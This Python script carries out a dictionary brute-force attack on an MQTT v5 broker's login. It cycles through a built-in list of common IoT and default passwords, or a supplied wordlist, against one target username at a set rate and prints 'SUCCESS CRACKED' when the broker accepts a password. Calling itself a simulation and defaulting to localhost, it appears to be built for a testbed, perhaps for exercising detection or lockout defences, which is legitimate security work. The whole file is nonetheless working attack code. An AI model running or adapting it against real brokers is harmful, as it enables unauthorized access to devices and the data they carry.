"""Automated credential brute-force attack simulation against an MQTT v5 broker."""

import argparse
import sys
import threading
import time

import paho.mqtt.client as mqtt

# Default list of common dictionary passwords for the attack
DEFAULT_PASSWORDS = [
    "123456",
    "password",
    "12345678",
    "qwerty",
    "admin",
    "welcome",
    "temp_sensor",
    "sensor123",
    "test",
    "guest",
    "smart_home",
    "iot_device",
    "default",
    "toor",
    "pass1234",
    "secret",
    "home123",
    "letmein",
    "root",
    "password123",
]


class BruteForceWorker:
    def __init__(self, host, port, username, client_id_prefix="brute_force"):
        self.host = host
        self.port = port
        self.username = username
        self.client_id_prefix = client_id_prefix
        self.answered = threading.Event()
        self.result_code = None

    def on_connect(self, client, userdata, flags, reason_code, properties=None):
        # Extract integer return code from MQTT v5 ReasonCode object
        rc = reason_code.value if hasattr(reason_code, "value") else int(reason_code)
        self.result_code = rc
        self.answered.set()

    def attempt(self, candidate_password, attempt_number, timeout=3.0):
        self.answered.clear()
        self.result_code = None

        cid = f"{self.client_id_prefix}_{attempt_number:03d}"

        if hasattr(mqtt, "CallbackAPIVersion"):
            client = mqtt.Client(
                mqtt.CallbackAPIVersion.VERSION2,
                client_id=cid,
                protocol=mqtt.MQTTv5,
            )
        else:
            client = mqtt.Client(
                client_id=cid,
                protocol=mqtt.MQTTv5,
            )

        client.on_connect = self.on_connect
        client.username_pw_set(self.username, candidate_password)

        try:
            client.connect(self.host, self.port, keepalive=10)
            client.loop_start()

            # Wait for broker CONNACK
            if self.answered.wait(timeout):
                return self.result_code
            else:
                return "TIMEOUT"
        except OSError as e:
            return f"CONN_ERROR: {e}"
        finally:
            try:
                client.disconnect()
            except Exception:
                pass
            client.loop_stop()


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--host", default="127.0.0.1", help="Broker host")
    parser.add_argument("--port", type=int, default=1885, help="Broker port")
    parser.add_argument("--target-user", default="test_sensor", help="Username to target")
    parser.add_argument("--wordlist", type=str, help="Path to custom password wordlist file (.txt)")
    parser.add_argument("--rate", type=float, default=5.0, help="Attempts per second (default: 5.0)")
    parser.add_argument("--client-id-prefix", default="brute_force", help="Client ID prefix for attack")
    args = parser.parse_args()

    # Load wordlist
    if args.wordlist:
        try:
            with open(args.wordlist, "r", encoding="utf-8", errors="ignore") as f:
                passwords = [line.strip() for line in f if line.strip()]
        except OSError as err:
            parser.exit(1, f"Failed to read wordlist: {err}\n")
    else:
        passwords = DEFAULT_PASSWORDS

    delay = 1.0 / args.rate if args.rate > 0 else 0.2

    print(f"\n=======================================================", flush=True)
    print(f" [ATTACK LAUNCHED] Credential Brute-Force", flush=True)
    print(f" Target: {args.host}:{args.port} | Account: '{args.target_user}'", flush=True)
    print(f" Wordlist Size: {len(passwords)} candidates | Rate: {args.rate} req/s", flush=True)
    print(f"=======================================================\n", flush=True)

    worker = BruteForceWorker(args.host, args.port, args.target_user, args.client_id_prefix)
    rejections = 0
    cracked_password = None
    start_time = time.time()

    try:
        for idx, candidate in enumerate(passwords, start=1):
            t_start = time.time()
            rc = worker.attempt(candidate, idx)

            if rc == 0:
                print(f" [!] [SUCCESS CRACKED] Password found on attempt {idx}: '{candidate}' (RC: 0)", flush=True)
                cracked_password = candidate
                break
            elif rc in (134, 135):
                print(f" [-] [REJECTED] Attempt {idx:02d}/{len(passwords)}: '{candidate}' -> Broker denied (RC: {rc})", flush=True)
                rejections += 1
            else:
                print(f" [?] [ERROR/TIMEOUT] Attempt {idx:02d}: '{candidate}' -> Outcome: {rc}", flush=True)
                rejections += 1

            # Rate throttling
            elapsed = time.time() - t_start
            time.sleep(max(0.0, delay - elapsed))

    except KeyboardInterrupt:
        print("\n\n[!] Attack interrupted by user.", flush=True)

    total_time = time.time() - start_time
    total_attempts = rejections + (1 if cracked_password else 0)

    print(f"\n=======================================================", flush=True)
    print(f" [ATTACK COMPLETE] Summary Report", flush=True)
    print(f" Total Attempts Sent:  {total_attempts}", flush=True)
    print(f" Broker Rejections:    {rejections}", flush=True)
    print(f" Total Duration:       {total_time:.2f} seconds", flush=True)
    print(f" Actual Speed:         {total_attempts / max(total_time, 0.001):.1f} attempts/sec", flush=True)
    print(f" Status:               {'CRACKED' if cracked_password else 'FAILED (Blocked)'}", flush=True)
    print(f"=======================================================\n", flush=True)


if __name__ == "__main__":
    main()